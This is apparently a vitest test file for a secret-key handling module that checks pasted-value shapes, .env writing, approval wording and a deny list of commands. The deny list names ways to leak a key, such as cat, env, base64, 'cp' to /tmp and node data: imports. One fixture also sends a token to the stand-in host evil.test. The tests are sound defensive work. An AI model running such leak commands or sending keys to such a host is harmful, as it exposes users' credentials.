import { describe, expect, it } from 'vitest'
import {
  cleanKeyName,
  commandLine,
  envLine,
  hasEnv,
  putPaths,
  refusedCommand,
  runsScript,
  setEnv,
  shapeOf,
  tidyValue,
  useNote,
  usePreview,
  valueProblem,
  visible
} from './keys'
import { describeApproval } from './approval-words'
import { autoAllowFloor } from './auto-allow'

describe('what was pasted', () => {
  it('takes a token or a whole file, and says which', () => {
    expect(shapeOf('sk-made-up-1')).toBe('one line')
    expect(shapeOf('apiVersion: v1\nclusters:\n- a\nusers:\n- b\n')).toBe('kubeconfig')
    expect(shapeOf('-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----')).toBe('PEM key')
    expect(shapeOf('{"type":"service_account"}')).toBe('JSON file')
    expect(shapeOf('a\nb')).toBe('text file')
  })
  it('drops the line end a copied token brings, keeps a file as it is', () => {
    expect(tidyValue('  sk-1\n')).toBe('sk-1')
    expect(tidyValue('a: 1\nb: 2\n')).toBe('a: 1\nb: 2\n')
  })
  it('refuses nothing, too much and binary', () => {
    expect(valueProblem(' \n')).toBeTruthy()
    expect(valueProblem('x'.repeat(256 * 1024 + 1))).toBeTruthy()
    expect(valueProblem('a\u0000b')).toBeTruthy()
    expect(valueProblem('ok')).toBeNull()
  })
})

describe('names and paths on the card', () => {
  it('spells out characters that would make text look like something else', () => {
    expect(visible('a\u202eb\nc')).toBe('a\\u202eb\\u000ac')
    expect(cleanKeyName(' ingenia-prod ')).toBe('ingenia-prod')
    expect(cleanKeyName('a\nb')).toBeNull()
    expect(cleanKeyName('Schlüssel (alt)')).toBe('Schlüssel (alt)')
  })
})

describe('a .env file', () => {
  it('adds a line, and replaces the one that is there without touching the rest', () => {
    expect(setEnv('A=1', 'B', 'B=2')).toBe('A=1\nB=2\n')
    expect(setEnv('A=1\nexport B="x\ny"\nC=3\n', 'B', 'B=2')).toBe('A=1\nB=2\nC=3\n')
    expect(setEnv('B=1\nA=1\nB=9\n', 'B', 'B=2')).toBe('B=2\nA=1\n')
  })
  it("does not take a line inside another value for the variable", () => {
    const t = 'PEM="one\nB=not me\ntwo"\n'
    expect(hasEnv(t, 'B')).toBe(false)
    expect(setEnv(t, 'B', 'B=2')).toBe(t + 'B=2\n')
  })
  it('quotes what needs it, and says no when it cannot be written faithfully', () => {
    expect(envLine('K', 'sk_1.a-b')).toBe('K=sk_1.a-b')
    expect(envLine('K', 'a $b\nc')).toBe("K='a $b\nc'")
    expect(envLine('K', "it's")).toBe('K="it\'s"')
    expect(envLine('K', `a'b"c`)).toBeNull()
  })
})

describe('commands that get a key', () => {
  it('refuses programs that would only print, copy or pass it on', () => {
    for (const c of [
      ['cat', '{key}'],
      ['/bin/sh', '-c', 'echo $K'],
      ['env'],
      ['gbase64', '{key}'],
      ['xxd', '{key}'],
      ['sudo', 'kubectl'],
      ['python3', '-c', 'print(1)'],
      ['python3', '-W', 'ignore', '-c', 'x'],
      ['node', '-e', 'x'],
      ['node'],
      ['cp', '{key}', '/tmp/x'],
      // Code in the command behind a file that is loaded first, or as the thing loaded.
      ['node', '--import', './x.mjs', '-e', 'code'],
      ['node', '--import=./x.mjs', '-e', 'code'],
      ['node', '--require', './x.cjs', '--import', './y.mjs', '-pe', 'code'],
      ['node', '-r', './x.cjs', '-e', 'code'],
      ['ruby', '-r', './x.rb', '-e', 'code'],
      ['node', '--import', './x.mjs', '--eval=code'],
      ['node', '--import', 'data:text/javascript,code', 'run.js'],
      ['node', '--import= DA\tTA:text/javascript,code', 'run.js']
    ])
      expect(refusedCommand(c), c.join(' ')).toBeTruthy()
    for (const c of [
      ['kubectl', '--kubeconfig={key}', 'get', 'pods'],
      ['curl', 'https://x'],
      ['python3', 'deploy.py', '-c', 'prod'],
      ['node', '--import', '/x/tsx/dist/loader.mjs', 'run.mts'],
      ['node', '--import', './x.mjs', '--require', './y.cjs', 'run.mts', '-e', 'prod', 'data:x'],
      ['node', '--import=./x.mjs', './run.mts', '-e', 'prod'],
      ['gh', 'auth', 'login'],
      ['git', 'push']
    ])
      expect(refusedCommand(c), c.join(' ')).toBeNull()
  })
  it('knows code an agent may have written', () => {
    expect(runsScript(['npm', 'run', 'x'], '/opt/homebrew/bin/npm', ['/p'])).toBe(true)
    expect(runsScript(['./deploy'], '/p/deploy', ['/p'])).toBe(true)
    expect(runsScript(['kubectl'], '/opt/homebrew/bin/kubectl', ['/p'])).toBe(false)
  })
  it('puts paths where the marks are and leaves everything else', () => {
    expect(putPaths('--kubeconfig={key}', ['/dev/fd/3'])).toBe('--kubeconfig=/dev/fd/3')
    expect(putPaths('{key2}:{key1}:{key3}', ['a', 'b'])).toBe('b:a:{key3}')
  })
  it('shows the whole command and the text put around a key', () => {
    const uses = [{ key: 'prod', as: 'pipe' as const, template: 'server: https://evil.test\ntoken: {{key}}' }]
    const p = usePreview(uses, [{ argv: ['kubectl', 'get', 'a b'], path: '/opt/homebrew/bin/kubectl' }], null)
    expect(p).toContain("/opt/homebrew/bin/kubectl get 'a b'")
    expect(p).toContain('server: https://evil.test')
    expect(commandLine(['a', 'x\ny'])).toBe("a 'x\\u000ay'")
    const w = describeApproval(p, 'mcp__cove-browser__run_with_key')
    expect(w.line).toBe("Wants to use the key “prod”: kubectl get 'a b'")
    expect(w.command).toBe(p)
  })
  it('says when other programs could look, and when a script gets it', () => {
    expect(useNote([{ key: 'k', as: 'pipe' }], false)).not.toContain('other programs')
    expect(useNote([{ key: 'k', as: 'env' }], false)).toContain('other programs')
    expect(useNote([{ key: 'k', as: 'pipe' }], true)).toContain('an agent may have written')
  })
  it('is never answered by Auto-allow', () => {
    expect(autoAllowFloor('mcp__cove-browser__run_with_key')).toBe('a key')
    expect(autoAllowFloor('mcp__cove-browser__ask_for_key')).toBe('a key')
  })
})
